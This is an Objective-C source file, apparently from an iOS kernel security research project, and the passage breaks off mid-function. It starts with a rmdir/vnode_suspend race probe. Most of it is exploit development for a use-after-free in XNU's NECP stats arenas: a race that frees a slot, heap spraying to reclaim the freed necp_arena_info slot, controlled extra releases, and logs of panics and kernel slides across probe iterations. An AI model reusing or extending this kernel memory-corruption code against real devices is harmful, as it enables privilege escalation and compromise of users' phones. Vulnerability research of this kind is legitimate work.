// ProbeVNLink.m
//
// vnode_link_lock / vnode_suspend protocol probe - CVE-2026-132409 candidate
// (iOS 27.3 VFS rework: VL_SUSPENDED wait in vnode_link_lock, stricter
//  vnode_suspend returning EBUSY, vnode_drain_with_timeout, v_owner handling).
//
// Old (27.0.1 / 27.2) code in rmdir_remove_orphaned_appleDouble() inlines
// vnode_suspend() as:
//
//     if (unlocked v_lflag & VL_SUSPENDED) -> *restart_flag=1; return EBUSY;
//     spin_lock(v_lock);
//     if (v_owner == NULL) { v_lflag |= VL_SUSPENDED; v_owner = current; }
//     unlock;
//     return 0;            <-- when v_owner != NULL it silently returns SUCCESS
//
// Two threads calling rmdir(2) on the SAME directory (only "._*" entries, so
// both first get ENOTEMPTY) can both pass the unlocked VL_SUSPENDED check:
// thread A sets v_owner=A; thread B then sees v_owner != NULL, skips setting
// VL_SUSPENDED, yet still returns 0 and runs VNOP_OPEN / VNOP_READDIR /
// unlink1("._*") / VNOP_CLOSE + retry VNOP_RMDIR concurrently WITHOUT holding
// the suspension. 27.3 makes vnode_suspend return EBUSY(0x10) on
// VL_SUSPENDED|VL_DRAIN|VL_TERMINATE or v_owner != NULL (caller sets
// restart_flag and retries after tsleep("rm AD",1)), and makes
// vnode_link_lock sleep on &vp->v_iocount ("vnode_link_lock_suspended") while
// VL_SUSPENDED is set (and vnode_suspend waits on VE_LINKCHANGE).
//
// ProbeVNLink()      : safe, single-threaded capability check.
// ProbeVNLinkRace()  : risky, v3.
//   Phase 0 (control): 6 threads concurrently rmdir() an EMPTY directory.
//                      Checks whether APFS ever returns 0 to >=2 callers on its
//                      own (idempotent re-rmdir); expected multi-ok = 0.
//   Phase 1 (control): 6 threads concurrently rmdir() a directory containing a
//                      normal file (must all get ENOTEMPTY).
//   Phase 2 (main)   : every epoch rebuilds D with K "._*" files, then releases
//                      8 rmdir(D) workers and 2 rename workers together.
//                      Rename workers do rename(D,D2) then rename(D2,D): this
//                      makes vnode_link_lock(D) race with the orphan-cleanup
//                      vnode_suspend(D) that 27.3 now mutually excludes.
//                      Flags epochs where rmdir() returned 0 for >=2 workers,
//                      or where a rename and an rmdir on the same vnode both
//                      succeeded, or where a rename-back and rmdir both
//                      succeeded. Flags a hang with a watchdog.
//
// Everything happens inside the app's own Documents directory.

#import <Foundation/Foundation.h>
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <limits.h>
#import <stdio.h>
#import <string.h>
#import <stdlib.h>
#import <stdint.h>
#import <stdatomic.h>
#import <sys/stat.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef O_UNIQUE
#define O_UNIQUE 0x00002000
#endif
#ifndef ENOTCAPABLE
#define ENOTCAPABLE 93
#endif

// ---- shared helpers -------------------------------------------------------

static double vnl_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static int vnl_create(const char *path, size_t bytes) {
    int fd = open(path, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) return -1;
    if (bytes) {
        char buf[64];
        memset(buf, 'A', sizeof buf);
        size_t off = 0;
        while (off < bytes) {
            size_t n = (bytes - off) < sizeof buf ? (bytes - off) : sizeof buf;
            if (write(fd, buf, n) != (ssize_t)n) break;
            off += n;
        }
    }
    close(fd);
    return 0;
}

static int vnl_fill_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        if (vnl_create(p, 1) != 0) return -1;
    }
    return 0;
}

static void vnl_wipe_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        unlink(p);
    }
    rmdir(dir);
}

// ---- safe capability probe ------------------------------------------------

void ProbeVNLink(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnlink: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_cap"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    const char *b = base.UTF8String;
    char dirA[PATH_MAX], dirB[PATH_MAX], dirC[PATH_MAX], fileF[PATH_MAX];
    snprintf(dirA, sizeof dirA, "%s/ad", b);
    snprintf(dirB, sizeof dirB, "%s/ctl", b);
    snprintf(dirC, sizeof dirC, "%s/uq", b);
    snprintf(fileF, sizeof fileF, "%s/f", b);

    // --- A: rmdir on a dir containing only "._*" files (orphan appleDouble cleanup)
    mkdir(dirA, 0700);
    vnl_fill_orphans(dirA, 4);
    errno = 0;
    double t0 = vnl_now();
    int rA = rmdir(dirA);
    double dtA = (vnl_now() - t0) * 1e6;
    int eA = errno;
    BOOL existsA = (access(dirA, F_OK) == 0);
    [[ProbeLog shared] log:@"vnlink: A orphan-rmdir -> ret=%d errno=%d(%s) exists=%d  (%.0f us)",
        rA, eA, strerror(eA), existsA ? 1 : 0, dtA];
    if (rA == 0 && !existsA) {
        [[ProbeLog shared] log:@"vnlink: A PATH HIT - orphan appleDouble cleanup ran (vnode_suspend + unlink1 + retry rmdir)"];
    } else if (eA == ENOTEMPTY) {
        [[ProbeLog shared] log:@"vnlink: A NOT HIT - rmdir returned ENOTEMPTY, appleDouble cleanup did not remove the files on this volume"];
    } else {
        [[ProbeLog shared] log:@"vnlink: A unexpected result - inspect before racing"];
    }
    if (existsA) vnl_wipe_orphans(dirA, 4);

    // --- B: control - normal file, rmdir must stay ENOTEMPTY
    mkdir(dirB, 0700);
    char nb[PATH_MAX];
    snprintf(nb, sizeof nb, "%s/normal.txt", dirB);
    vnl_create(nb, 1);
    errno = 0;
    int rB = rmdir(dirB);
    int eB = errno;
    [[ProbeLog shared] log:@"vnlink: B control-rmdir(normal file) -> ret=%d errno=%d(%s) (expect -1/66)",
        rB, eB, strerror(eB)];
    unlink(nb); rmdir(dirB);

    // --- C: O_UNIQUE capability on the directory
    mkdir(dirC, 0700);
    errno = 0;
    int fdC = open(dirC, O_RDONLY | O_UNIQUE);
    int eC = errno;
    if (fdC >= 0) {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> fd=%d (vnode_hasmultipath EARLY-OUT for VDIR; dir link_lock not reached by this route)", fdC];
        close(fdC);
    } else {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> -1 errno=%d(%s)%s",
            eC, strerror(eC), eC == ENOTCAPABLE ? "  [ENOTCAPABLE = vnode_hasmultipath reached vnode_link_lock on the dir]" : ""];
    }
    rmdir(dirC);

    // --- D: O_UNIQUE on a regular file (always goes through vnode_link_lock)
    vnl_create(fileF, 1);
    errno = 0;
    int fdD = open(fileF, O_RDONLY | O_UNIQUE);
    int eD = errno;
    [[ProbeLog shared] log:@"vnlink: D open(file, O_UNIQUE) -> %s errno=%d(%s) (regular file: hasmultipath always takes vnode_link_lock)",
        fdD >= 0 ? "ok" : "-1", eD, strerror(eD)];
    if (fdD >= 0) close(fdD);

    [fm removeItemAtPath:base error:nil];
    [[ProbeLog shared] log:@"vnlink: capability done"];
}

// ---- risky v27 probe: NECP stats-arena race - probe26 timed burst/V1 + defunct (pid_shutdown_sockets self) + X identify + controlled stale release ----
//
// probe26 result (B1, 2.3s, run 49787274957): D=1 hit. Timed 512-arena burst
// reclaimed the freed naiA slot with a spray arena X; V1 ADD_FLOW(stats) on fdA
// bound flowA to arena X (cross-arena alias, retain). close(fdA) released the
// alias ref (extra release) + flowA -> naiX stored 2 vs true 3 (deficit 1).
// Closing the 512 spray fds then hit the predicted panic: nai_use_count > 0 at
// necp_client.c:11749 from necpop_close -> necp_destroy_client ->
// necp_destroy_client_flow_registration (0xa49f02c <- 0xa49e9e8 <- 0xa49e4c4):
// destroy(TRUE) freed naiX silently (kstats cache already empty after
// destroy_flow_stats), then the stale flowX release read the zeroed nai.
// B0 was D=0 (V1 created a new arena; 512 fds staged/closed clean).
//
// probe27:
//   - Phase A2 tests defunct capability: pid_shutdown_networking(self,1) /
//     syscall 436 -> necp_fd_defunct() for our NECP fds (and sockets). If it
//     returns 0 it defuncts the old arena (active release, stats freed, pages
//     redirected) and ADD_FLOW(stats) on the same fd must build a new arena and
//     close cleanly.
//   - Phase B same as probe26 up to V1. If defunct_ok:
//     * identify X: REMOVE client from every staged spray fd. Non-X fds (count
//       3) arm the 10s callout and drop to active+list=2; X (count 4) drops to
//       active+list+flowA=3. Only X's su uaddr stays readable (flowA keeps the
//       shared slab/segment mapped) -> safe_read oracle.
//     * close non-X fds and fdA (deficit 1 on naiX: stored 1, true active+list=2).
//     * add flow2 on fdX (stored 1->2), flow3 (2->3), bogus REMOVE arms callout,
//       REMOVE_FLOW flow3 (stored 3->2; deficit; kstats2 live).
//     * defunct self: mredirect releases active (2->1, active=NULL), frees flow2
//       stats (cache empty), marks arena defunct; flow2 stays alive with
//       stats_arena=naiX and kstats NULL.
//     * callout fires [10,11]s after rearm: fdX active NULL, list naiX count 1 ->
//       unlink -> release 1->0 -> necp_arena_info_free(naiX) destroys arena X
//       cleanly (cache empty!) and frees naiX while flow2 still points at it.
//     * pool2 burst (staged fresh fds, paced across the callout window) tries to
//       reclaim the freed naiX slot with a fresh necp_arena_info naiY.
//     * REMOVE_FLOW flow2 -> stale release on slot: if reclaimed by live naiY,
//       use_count 3->2 (no panic, controlled extra release); if zeroed -> 11749.
//     * D<=0 attempts: identification finds 0 survivors -> clean fallback close.
//
// probe25 result (B0, 2.0s): D=1 hit. The 10s idle callout freed arena A and left
// fd_data->stats_arena_active dangling. V1 ADD_FLOW(stats) then passed the
// nai_arena/flags checks and trapped at skmem_cache_batch_alloc
// (brk #0x5519, per-CPU cache bounds check, pc 0xa79faa0): the reclaimed slot's
// "nai_arena" pointed to garbage whose +0x178 "kstats cache" had
// skm_cpu_cache_count(+0x208)==0 and objsize(+0xa8)==0x0000043c00000000.
// Confirmed by ips thread stack: the panicking thread was the probe worker at V1
// (same caller frames as probe24), after all spray threads were joined.
//
// Why: struct necp_arena_info (104B) is a KALLOC_TYPE_DEFINE zone in the 128B
// kalloc size bucket. 27.0.1 has 173 unique signatures in that bucket sharing
// only 14 randomized signature zones (kt budget 260), so ~12 signatures share
// necp_arena_info's zone per boot. The freed nai slot can therefore be taken by
// any 128B kalloc_type object allocated on the callout CPU, not only by our nai.
//
// zfree() zeroes freed elements, so a dangling slot that stays free reads
// nai_arena==NULL (probe24 panic at 12197); a slot with non-NULL +0x18 was
// reallocated after the callout.
//
// probe27 strategy:
//   1) Raise RLIMIT_NOFILE (log before/after) and pre-stage N necp fd+client
//      pairs across 8 threads BEFORE the callout. After the callout frees naiA,
//      a burst of ADD_FLOW(stats) calls performs zalloc(necp_arena_info) from
//      the 128B zone on all CPUs. Within one arena creation the nai zalloc is
//      the FIRST 128B-zone allocation, so the first allocation after the free
//      on the callout CPU is likely a spray nai if our burst is dense.
//   2) Oracle: the anchor flow's ustats uaddr (buf+52) is mapped into our task
//      via IOSKRegionMapper while its segment exists. We touch the page once
//      right after anchor ADD_FLOW so mincore vec bit0=1. After cleanup, if vec
//      bit0 is still 1, poll mincore every 0.5ms; when bit0 clears (2 hits) the
//      arena is being destroyed -> trigger the burst immediately.
//      If vec bit0 is already 0 after cleanup (segment unmapped when objects
//      were freed), fall back to a paced burst covering cleanup+9.9..11.6s
//      (callout deadline = rearm+10s, leeway 1s, so fire in [10.0,11.0]s).
//   3) If the freed slot is reclaimed by one of our spray nai (arena X):
//      V1 ADD_FLOW(stats) allocates kstats from X's cache, retains naiX
//      (stored 3->4) and binds flowA to naiX (cross-arena alias).
//      close(fdA): destroy_flow_stats frees flowA kstats; destroy(TRUE) active
//      alias release 4->3, active=NULL (extra release fdA never owned); then
//      destroy_client(flowA) release 3->2. True refs on X = activeX+listX+
//      flowX = 3, stored = 2 -> deficit 1.
//      Closing fdX: destroy_flow_stats frees flowX kstats (cache empty);
//      destroy(TRUE) VERIFY(>=2) passes at stored 2 -> release 2->1,
//      active=NULL; list release 1->0 -> necp_arena_info_free(naiX) succeeds
//      (arenaX unmapped/released, naiX zfreed); unlock -> destroy_client(flowX)
//      -> release reads zeroed naiX -> nai_use_count>0 panic (necp_client.c:11749).
//   4) D=0: V1 creates a new arena cleanly; fdA close + spray fd closes clean.
//      D<0: callout no-op; V1 uses old arena cleanly.
// Attempts 2.0/2.3/2.6/2.0/2.4s. Phase A = capability + vec baseline.
//
// probe27 result (ab006fc): A2 pid_shutdown_networking(self,1) = -1 EPERM (MAC
// proc_check_suspend_resume denies; defunct path unreachable from app). B0/B1
// D<=0 clean; B2 2.6s hit D>=2 -> chain VERIFY 11764 at first cleanup REMOVE
// (panic-full-2026-12-16-201742, slide 0x3c89c000, stack necp_arena_info_free
// <- destroy_client_flow_registration <- destroy_client <- necp_client_remove).
//
// probe29 run (5335da7): B0 D=0 (IDENT pagematch=0 any_diff=1277952, IDENT2
// survivors=0, clean fallback); B1 hit D>=2 -> chain VERIFY 11764 at cleanup
// first REMOVE (panic 21:32:06.277, slide 0x37980000). No D=1 attempt reached.
// Race D distribution is mostly D=0 or D>=2; D=1 is rare, and D>=2 always
// panics in the REMOVE-based cleanup.
//
// probe30 (close-direct, D-tolerant): no REMOVE-based cleanup, no callout, no
// orphan trick. One fdA with a 2048-client pool sorted by client_id; flows:
// anchor (1 flow) on largest client (rank N-1), 6 adder clients (1 flow each,
// flow-cycle churned) at ranks ~{3/4,5/7..} evenly spaced (gap ~292 clients),
// 32 ballast clients x4 flows below rank tail[0]. After churn stop/join, T=135
// flows remain on one arena. close(fdA) destroys all flow stats in-lock (cache
// empty), then destroy(TRUE) releases active + unlinks nai from list (chain
// NULL!), then unlock; destroy_client clients ascending releases flows:
// for deficit D (stored = 2+T-D, D<=T) nai is freed cleanly on release #(T-D)
// with chain NULL and cache empty, and the last D flow releases are STALE
// releases on the freed slot. With D=1..6 the tail releases are separated by
// ~292 spacer clients (~120us destroy window) while an 8-thread paced fresh-arena
// ADD_FLOW burst (512 fresh fds, 80us sleep) runs concurrently: a zalloc'd
// naiY completed past both arena_create retains absorbs the stale release
// (decrement, no panic). D=0 closes cleanly (no stale release).
// After close returns: sleep 4s (device loses probe.log lines written <~2.5s
// before a panic), then sweep-close all burst fds: an absorbed deficit makes
// the deficit fd's close hit 11749 (or active VERIFY) -> definitive signal;
// all-clean sweep => D=0 and we continue to the next attempt.
// probe28 run 1 (50ba816): B0..B3 IDENT survivors=0 (D=0, no race hit; thread_call
// re-arm updates the pending deadline, so earlier arms are superseded); B4 hit
// D>=2 and panicked chain VERIFY 11764 at cleanup REMOVE (panic 21:15:19.784,
// slide 0x3e254000). Fix in probe29: X identification primarily by page-matching
// V1's uaddr against the spray su uaddrs (no syscalls); REMOVE/safe_read survivor
// check only as fallback when pagematch==0. Non-X spray fds are cleanly closed
// and fresh fds opened for the final burst (close() does not arm the callout).
// Pool raised to 2048 clients (A3 calib: arena-create ~40us, empty-client close
// ~0.5us -> stale window ~1ms vs arena-create 40us).
//
// probe28 (no defunct): after D=1 burst/V1, close owner fdX FIRST -> orphan naiX
// (chain null, stored=1 = f1 only, arena alive, fdA.active still alias). Add f2
// (pool MAX-id client) + f3 (other) -> count 3; bogus REMOVE arms 10s callout;
// REMOVE_FLOW f3 -> count 2. Callout (force=FALSE) active branch sees count==2,
// releases the alias ref 2->1 and clears fdA.active -> naiX stored=1 vs 2 real
// flows (deficit 1, chain null). Pool of 1024 empty clients on fdA: f1 is on
// MIN-id client, f2 on MAX-id client. close(fdA) in-lock destroys both flows'
// stats (kstats cache empty) and moves all clients to clients_to_close; ascending
// RB order destroys cA_min first -> f1 release 1->0 frees naiX cleanly (chain
// null, cache empty, arena torn down); ~1022 spacer clients follow (window W);
// cB_max f2 release is then a STALE release on the freed slot. A concurrent
// 8-thread fresh-arena burst (ADD_FLOW stats on the 511 re-staged burst fds)
// tries to occupy the slot with a naiY that got past both arena_create retains
// before the stale release -> use_count decrement, no panic (phase-37 style
// controlled extra release without defunct). If missed -> 11749 panic.
// Phase A3 calibration logs arena-create latency vs empty-client close cost.

#include <sys/mman.h>
#include <sys/resource.h>
#include <dlfcn.h>
#include <sched.h>
#include <mach/mach.h>
#include <mach/vm_map.h>

#define SYS_NECP_OPEN 501
#define SYS_NECP_CLIENT_ACTION 502

#define P26_STATS_SIZE 168u
#define P26_CCLIENT_FLOWS 4
#define P26_BURST_FLOWS 64
#define P26_ADDER_WORKERS 6
#define P26_BALL_CLIENTS 32
#define P26_BALL_FLOWS 4
#define P26_SPRAY_THREADS 8
#define P26_SPRAY_CAP 512
#define P28_POOL 2048
#define P30_POOL 2048

struct p26_warg {
    int kind;
    int idx;
    int fd;
    uint8_t cid[16];
    uint8_t regid[16];
};

struct p26_spray_arg {
    int tid;
    int quota;
    int interval_us;
};

static atomic_int g_p26_stop;
static atomic_long g_p26_add_client_ok, g_p26_add_client_err;
static atomic_long g_p26_add_flow_ok, g_p26_add_flow_stats, g_p26_add_flow_err;
static atomic_long g_p26_rm_flow_ok, g_p26_rm_flow_err;
static atomic_long g_p26_rm_client_ok, g_p26_rm_client_err;
static atomic_long g_p26_cycles, g_p26_sched_calls, g_p26_bogus_ok, g_p26_sched_other;
static atomic_long g_p26_burst_cycles, g_p26_burst_add_ok, g_p26_burst_add_stats, g_p26_burst_add_err, g_p26_burst_rm_ok, g_p26_burst_rm_err;
static atomic_long g_p26_ball_client_ok, g_p26_ball_client_err, g_p26_ball_flow_ok, g_p26_ball_flow_err;

// spray pool state
static atomic_int g_p26_staged;             // number of fds with a ready client
static atomic_int g_p26_flow_ok;            // arena creations that returned 0
static atomic_int g_p26_flow_fail;
static int g_p26_spray_fds[P26_SPRAY_CAP];
static uint8_t g_p26_spray_ready[P26_SPRAY_CAP];  // client exists for this fd
static uint8_t g_p26_spray_cids[P26_SPRAY_CAP][16];
static uint64_t g_p26_spray_uaddrs[P26_SPRAY_CAP];
static uint8_t g_p26_rm_ok_idx[P26_SPRAY_CAP];
static uint8_t g_p26_flow_ok_idx[P26_SPRAY_CAP];

// burst gate: 0 = wait, 1 = go, 2 = stop without burst
static pthread_mutex_t g_p26_gate_mu = PTHREAD_MUTEX_INITIALIZER;
static pthread_cond_t g_p26_gate_cv = PTHREAD_COND_INITIALIZER;
static int g_p26_gate = 0;

static void p26_gate_set(int v) {
    pthread_mutex_lock(&g_p26_gate_mu);
    g_p26_gate = v;
    pthread_cond_broadcast(&g_p26_gate_cv);
    pthread_mutex_unlock(&g_p26_gate_mu);
}

static int p26_uuid_nonzero(const uint8_t *p) {
    for (int i = 0; i < 16; i++) {
        if (p[i]) return 1;
    }
    return 0;
}

static int p26_uuid_equal(const uint8_t *a, const uint8_t *b) {
    return memcmp(a, b, 16) == 0;
}

static long p26_add_client(int fd, uint8_t *cid) {
    memset(cid, 0, 16);
    uint8_t params[9];
    params[0] = 250;                 // NECP_CLIENT_PARAMETER_FLAGS
    uint32_t tlvlen = 4;
    uint32_t flagsv = 0;
    memcpy(params + 1, &tlvlen, 4);
    memcpy(params + 5, &flagsv, 4);
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 1, cid, (size_t)16, params, (size_t)9);
}

static long p26_add_flow(int fd, const uint8_t *cid, uint8_t *buf) {
    memset(buf, 0, 60);
    uint16_t flags = 0;
    uint16_t sc = 1;
    memcpy(buf + 32, &flags, 2);
    memcpy(buf + 34, &sc, 2);
    uint32_t st = 1, sv = 1, ss = P26_STATS_SIZE;   // TCP, ver 1, size 168
    memcpy(buf + 36, &st, 4);
    memcpy(buf + 40, &sv, 4);
    memcpy(buf + 44, &ss, 4);
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 17, cid, (size_t)16, buf, (size_t)60);
}

static long p26_remove_flow(int fd, const uint8_t *regid) {
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 18, regid, (size_t)16, NULL, (size_t)0);
}

static long p26_remove_client(int fd, const uint8_t *cid) {
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 2, cid, (size_t)16, NULL, (size_t)0);
}

static long p26_remove_bogus(int fd) {
    static const uint8_t bogus[16] = {
        0xde, 0xad, 0xbe, 0xef, 0x11, 0x22, 0x33, 0x44,
        0x55, 0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb, 0xcc
    };
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 2, bogus, (size_t)16, NULL, (size_t)0);
}

static uint32_t p45_head(const uint8_t *id) {
    uint32_t v = 0;
    memcpy(&v, id, 4);
    return v;
}

// Try ADD_FLOW on a list of pool client indices; returns 0 and writes regid/buf on success.
// Logs exact errno of the last failure via senderr and chosen index via chosen.
static long p44_add_flow_try(int fd, const uint8_t *pool16, const int *idxs, int n,
                             uint8_t *buf, int *chosen, int *senderr) {
    int le = 0;
    for (int k = 0; k < n; k++) {
        errno = 0;
        long f = p26_add_flow(fd, pool16 + (size_t)idxs[k] * 16, buf);
        if (f == 0 && p26_uuid_nonzero(buf + 16)) {
            if (chosen) *chosen = idxs[k];
            if (senderr) *senderr = 0;
            return 0;
        }
        le = errno;
    }
    if (chosen) *chosen = -1;
    if (senderr) *senderr = le;
    return -1;
}

// probe28 final burst: fresh arena creations (ADD_FLOW stats) on restaged fds, racing close(fdA)
static atomic_int g_p28_next, g_p28_ok, g_p28_fail, g_p28_ready_threads;
static int g_p28_burst_fds[P26_SPRAY_CAP];
static uint8_t g_p28_burst_cids[P26_SPRAY_CAP][16];
static uint8_t g_p28_burst_ready[P26_SPRAY_CAP];

static void *p28_final_worker(void *arg) {
    (void)arg;
    pthread_mutex_lock(&g_p26_gate_mu);
    atomic_fetch_add(&g_p28_ready_threads, 1);
    while (g_p26_gate == 0) {
        pthread_cond_wait(&g_p26_gate_cv, &g_p26_gate_mu);
    }
    int gate = g_p26_gate;
    pthread_mutex_unlock(&g_p26_gate_mu);
    if (gate != 1) return NULL;
    for (;;) {
        int idx = atomic_fetch_add(&g_p28_next, 1);
        if (idx >= P26_SPRAY_CAP) break;
        if (!g_p28_burst_ready[idx]) continue;
        uint8_t b[60];
        long f = p26_add_flow(g_p28_burst_fds[idx], g_p28_burst_cids[idx], b);
        if (f == 0) atomic_fetch_add(&g_p28_ok, 1);
        else atomic_fetch_add(&g_p28_fail, 1);
    }
    return NULL;
}

// probe30 final burst: paced fresh-arena creations racing close(fdA)
struct p30_barg {
    int tid;
    int per;
    int fd_count;
    int sleep_us;
};
static int g_p30_fds[P26_SPRAY_CAP];
static uint8_t g_p30_cids[P26_SPRAY_CAP][16];
static uint8_t g_p30_ready[P26_SPRAY_CAP];
static uint8_t g_p30_regids[P26_SPRAY_CAP][16];
static uint8_t g_p31_extra_regids[P26_SPRAY_CAP][2][16];
static uint8_t g_p43_addregs[P26_SPRAY_CAP][16];
static atomic_int g_p30_ok, g_p30_fail, g_p30_ready_threads;

static int p30_cmp16(const void *a, const void *b) {
    return memcmp(a, b, 16);
}

static void *p30_burst_worker(void *arg) {
    struct p30_barg *b = (struct p30_barg *)arg;
    pthread_mutex_lock(&g_p26_gate_mu);
    atomic_fetch_add(&g_p30_ready_threads, 1);
    while (g_p26_gate == 0) {
        pthread_cond_wait(&g_p26_gate_cv, &g_p26_gate_mu);
    }
    int gate = g_p26_gate;
    pthread_mutex_unlock(&g_p26_gate_mu);
    if (gate != 1) return NULL;
    int base = b->tid * b->per;
    int end = base + b->per;
    if (end > b->fd_count) end = b->fd_count;
    for (int i = base; i < end; i++) {
        if (!g_p30_ready[i]) continue;
        uint8_t buf[60];
        long f = p26_add_flow(g_p30_fds[i], g_p30_cids[i], buf);
        if (f == 0) {
            atomic_fetch_add(&g_p30_ok, 1);
            memcpy(g_p30_regids[i], buf + 16, 16);
        } else {
            atomic_fetch_add(&g_p30_fail, 1);
        }
        if (b->sleep_us > 0) usleep((useconds_t)b->sleep_us);
    }
    return NULL;
}

// probe31 reclaim pool: fresh arenas created on paced new fds while the global
// necp_close_empty_arenas_callout frees the promoted burst arenas; one of these
// must reclaim the freed nai slot that fdY->stats_arena_active still points to.
#define P31_RECLAIM_MAX 1024
struct p31_rarg {
    int tid;
    int per;
    int pace_us;
    double start_at;
};
static int g_p31_rc_fds[P31_RECLAIM_MAX];
static uint8_t g_p31_rc_cids[P31_RECLAIM_MAX][16];
static uint64_t g_p31_rc_su[P31_RECLAIM_MAX];
static uint8_t g_p31_rc_ready[P31_RECLAIM_MAX];
static int g_p31_reclaim_count;

static void *p31_reclaim_worker(void *arg) {
    struct p31_rarg *a = (struct p31_rarg *)arg;
    while (vnl_now() < a->start_at) usleep(200);
    int base = a->tid * a->per;
    int end = base + a->per;
    if (end > g_p31_reclaim_count) end = g_p31_reclaim_count;
    for (int i = base; i < end; i++) {
        uint8_t cid[16], buf[60];
        int sfd = -1;
        errno = 0;
        long s = syscall(SYS_NECP_OPEN, 0);
        if (s >= 0) sfd = (int)s;
        if (sfd >= 0) {
            long r = p26_add_client(sfd, cid);
            if (r == 0 && p26_uuid_nonzero(cid)) {
                long f = p26_add_flow(sfd, cid, buf);
                if (f == 0) {
                    uint64_t su = 0;
                    memcpy(&su, buf + 52, 8);
                    if (su != 0 && p26_uuid_nonzero(buf + 16)) {
                        g_p31_rc_fds[i] = sfd;
                        memcpy(g_p31_rc_cids[i], cid, 16);
                        g_p31_rc_su[i] = su;
                        g_p31_rc_ready[i] = 1;
                        sfd = -1;   // owned by the candidate table now
                    }
                }
            }
        }
        if (sfd >= 0) close(sfd);
        if (a->pace_us > 0) usleep((useconds_t)a->pace_us);
    }
    return NULL;
}

struct p43_norm_arg {
    int fd;
    int mode;           // 0 = REMOVE_CLIENT(train), 1 = REMOVE_FLOW(single)
    uint8_t id[16];
    double start_at;
    double dt;
    long ret;
    int err;
};
static void *p43_norm_thread(void *arg) {
    struct p43_norm_arg *a = (struct p43_norm_arg *)arg;
    while (vnl_now() < a->start_at) { /* spin for accurate relative start */ }
    double t0 = vnl_now();
    errno = 0;
    if (a->mode == 0) a->ret = p26_remove_client(a->fd, a->id);
    else a->ret = p26_remove_flow(a->fd, a->id);
    a->err = errno;
    a->dt = vnl_now() - t0;
    return NULL;
}

static void *p26_worker(void *arg) {
    struct p26_warg *wa = (struct p26_warg *)arg;
    int fd = wa->fd;

    if (wa->kind == 0) {
        // client-cycle: ADD client, 4 stats flows, REMOVE client
        while (!atomic_load(&g_p26_stop)) {
            uint8_t cid[16];
            long r = p26_add_client(fd, cid);
            int e = errno;
            if (r != 0) {
                atomic_fetch_add(&g_p26_add_client_err, 1);
                if (e == ENOENT || e == EINVAL || e == EBADF) usleep(20);
                continue;
            }
            atomic_fetch_add(&g_p26_add_client_ok, 1);
            for (int k = 0; k < P26_CCLIENT_FLOWS; k++) {
                uint8_t buf[60];
                long fr = p26_add_flow(fd, cid, buf);
                if (fr == 0) {
                    atomic_fetch_add(&g_p26_add_flow_ok, 1);
                    uint64_t su = 0;
                    memcpy(&su, buf + 52, 8);
                    if (su) atomic_fetch_add(&g_p26_add_flow_stats, 1);
                } else {
                    atomic_fetch_add(&g_p26_add_flow_err, 1);
                    break;
                }
            }
            long rr = p26_remove_client(fd, cid);
            if (rr == 0) atomic_fetch_add(&g_p26_rm_client_ok, 1);
            else atomic_fetch_add(&g_p26_rm_client_err, 1);
            atomic_fetch_add(&g_p26_cycles, 1);
        }
    } else if (wa->kind == 1) {
        // flow-cycle on persistent client: REMOVE_FLOW, ADD_FLOW(+stats)
        int have = p26_uuid_nonzero(wa->regid);
        while (!atomic_load(&g_p26_stop)) {
            if (have) {
                long rr = p26_remove_flow(fd, wa->regid);
                int re = errno;
                if (rr == 0) {
                    atomic_fetch_add(&g_p26_rm_flow_ok, 1);
                    have = 0;
                } else {
                    atomic_fetch_add(&g_p26_rm_flow_err, 1);
                    if (re == ENOENT) have = 0;
                    else { usleep(20); continue; }
                }
            }
            uint8_t buf[60];
            long fr = p26_add_flow(fd, wa->cid, buf);
            int fe = errno;
            if (fr == 0) {
                atomic_fetch_add(&g_p26_add_flow_ok, 1);
                uint64_t su = 0;
                memcpy(&su, buf + 52, 8);
                if (su) atomic_fetch_add(&g_p26_add_flow_stats, 1);
                memcpy(wa->regid, buf + 16, 16);
                have = p26_uuid_nonzero(wa->regid);
            } else {
                atomic_fetch_add(&g_p26_add_flow_err, 1);
                if (fe == ENOENT || fe == EINVAL) usleep(30);
            }
            atomic_fetch_add(&g_p26_cycles, 1);
        }
    } else {
        // scheduler: bogus REMOVE to hit the use_count==3 idle check
        while (!atomic_load(&g_p26_stop)) {
            long r = p26_remove_bogus(fd);
            int e = errno;
            atomic_fetch_add(&g_p26_sched_calls, 1);
            if (r == 0) atomic_fetch_add(&g_p26_bogus_ok, 1);
            else if (e != ENOENT) atomic_fetch_add(&g_p26_sched_other, 1);
        }
    }
    return NULL;
}

static void *p26_burst_worker(void *arg) {
    int fd = (int)(intptr_t)arg;
    while (!atomic_load(&g_p26_stop)) {
        uint8_t cid[16];
        memset(cid, 0, 16);
        long r = p26_add_client(fd, cid);
        if (r != 0 || !p26_uuid_nonzero(cid)) {
            atomic_fetch_add(&g_p26_burst_add_err, 1);
            usleep(20);
            continue;
        }
        for (int k = 0; k < P26_BURST_FLOWS; k++) {
            uint8_t buf[60];
            long fr = p26_add_flow(fd, cid, buf);
            if (fr == 0) {
                atomic_fetch_add(&g_p26_burst_add_ok, 1);
                uint64_t su = 0;
                memcpy(&su, buf + 52, 8);
